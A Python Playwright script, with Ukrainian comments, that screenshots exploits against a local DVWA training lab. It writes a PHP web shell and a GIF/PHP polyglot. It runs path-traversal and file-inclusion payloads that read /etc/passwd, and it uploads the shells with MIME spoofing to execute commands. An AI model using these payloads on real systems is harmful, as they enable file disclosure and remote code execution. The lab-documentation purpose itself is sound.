#!/usr/bin/env python3
"""Збір візуальних доказів (знімки екрана) з розгорнутого DVWA.

Передумови: DVWA запущено (scripts/deploy_dvwa.sh), БД створено, admin/password.
Знімки робляться headed-браузером (chrome) під віртуальним дисплеєм, тож у кадр
потрапляє рядок адреси з пейлоадом. Вивід: docs/img/shot_*.png.

Запуск:
    Xvfb :99 -screen 0 1300x950x24 &
    DISPLAY=:99 BASE=http://127.0.0.1:8000 python3 scripts/capture_evidence.py
"""
import os, subprocess, time
from playwright.sync_api import sync_playwright

BASE = os.environ.get("BASE", "http://127.0.0.1:8000")
OUT  = os.environ.get("OUT",  os.path.join(os.path.dirname(__file__), "..", "docs", "img"))
OUT  = os.path.abspath(OUT)
os.makedirs(OUT, exist_ok=True)

# синтетичні корисні навантаження (жодних сторонніх даних)
WS   = "/tmp/shell.php";      open(WS, "w").write("<?php system($_GET['cmd']); ?>\n")
GIF  = b"GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x00\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;"
POLY = "/tmp/fileshell.jpg";  open(POLY, "wb").write(GIF + b"\n<?php system($_GET['cmd']); ?>\n")

def grab(name):
    time.sleep(0.8)
    subprocess.run(["import", "-window", "root", os.path.join(OUT, name + ".png")],
                   env={**os.environ, "DISPLAY": os.environ.get("DISPLAY", ":99")}, check=True)

def sec(pg, lvl):
    pg.goto(f"{BASE}/security.php"); pg.select_option("select[name=security]", lvl)
    pg.click("input[name=seclev_submit]"); pg.wait_for_load_state("networkidle")

with sync_playwright() as p:
    b = p.chromium.launch(channel="chrome", headless=False,
        args=["--no-sandbox", "--disable-dev-shm-usage", "--start-maximized",
              "--window-position=0,0", "--window-size=1300,950", "--disable-infobars"])
    ctx = b.new_context(viewport=None); pg = ctx.new_page()
    pg.goto(f"{BASE}/login.php"); pg.fill("input[name=username]", "admin")
    pg.fill("input[name=password]", "password"); pg.click("input[name=Login]"); pg.wait_for_load_state("networkidle")

    sec(pg, "low");    pg.goto(f"{BASE}/vulnerabilities/fi/?page=/etc/passwd"); grab("shot_fi_low")
    sec(pg, "medium"); pg.goto(f"{BASE}/vulnerabilities/fi/?page=....//....//....//....//....//etc/passwd"); grab("shot_fi_medium")
    sec(pg, "high");   pg.goto(f"{BASE}/vulnerabilities/fi/?page=file:///etc/passwd"); grab("shot_fi_high")

    sec(pg, "low"); pg.goto(f"{BASE}/vulnerabilities/upload/")
    pg.set_input_files("input[name=uploaded]", WS); pg.click("input[name=Upload]"); pg.wait_for_load_state("networkidle")
    pg.goto(f"{BASE}/hackable/uploads/shell.php?cmd=id"); grab("shot_upload_low")

    sec(pg, "medium"); pg.goto(f"{BASE}/vulnerabilities/upload/")
    pg.set_input_files("input[name=uploaded]", {"name": "shell.php", "mimeType": "image/jpeg", "buffer": open(WS, "rb").read()})
    pg.click("input[name=Upload]"); grab("shot_upload_medium")

    sec(pg, "high"); pg.goto(f"{BASE}/vulnerabilities/upload/")
    pg.set_input_files("input[name=uploaded]", {"name": "fileshell.jpg", "mimeType": "image/jpeg", "buffer": open(POLY, "rb").read()})
    pg.click("input[name=Upload]"); pg.wait_for_load_state("networkidle")
    sec(pg, "low"); pg.goto(f"{BASE}/vulnerabilities/fi/?page=../../hackable/uploads/fileshell.jpg&cmd=id"); grab("shot_upload_high")
    print("Готово: знімки збережено у", OUT)
    ctx.close(); b.close()
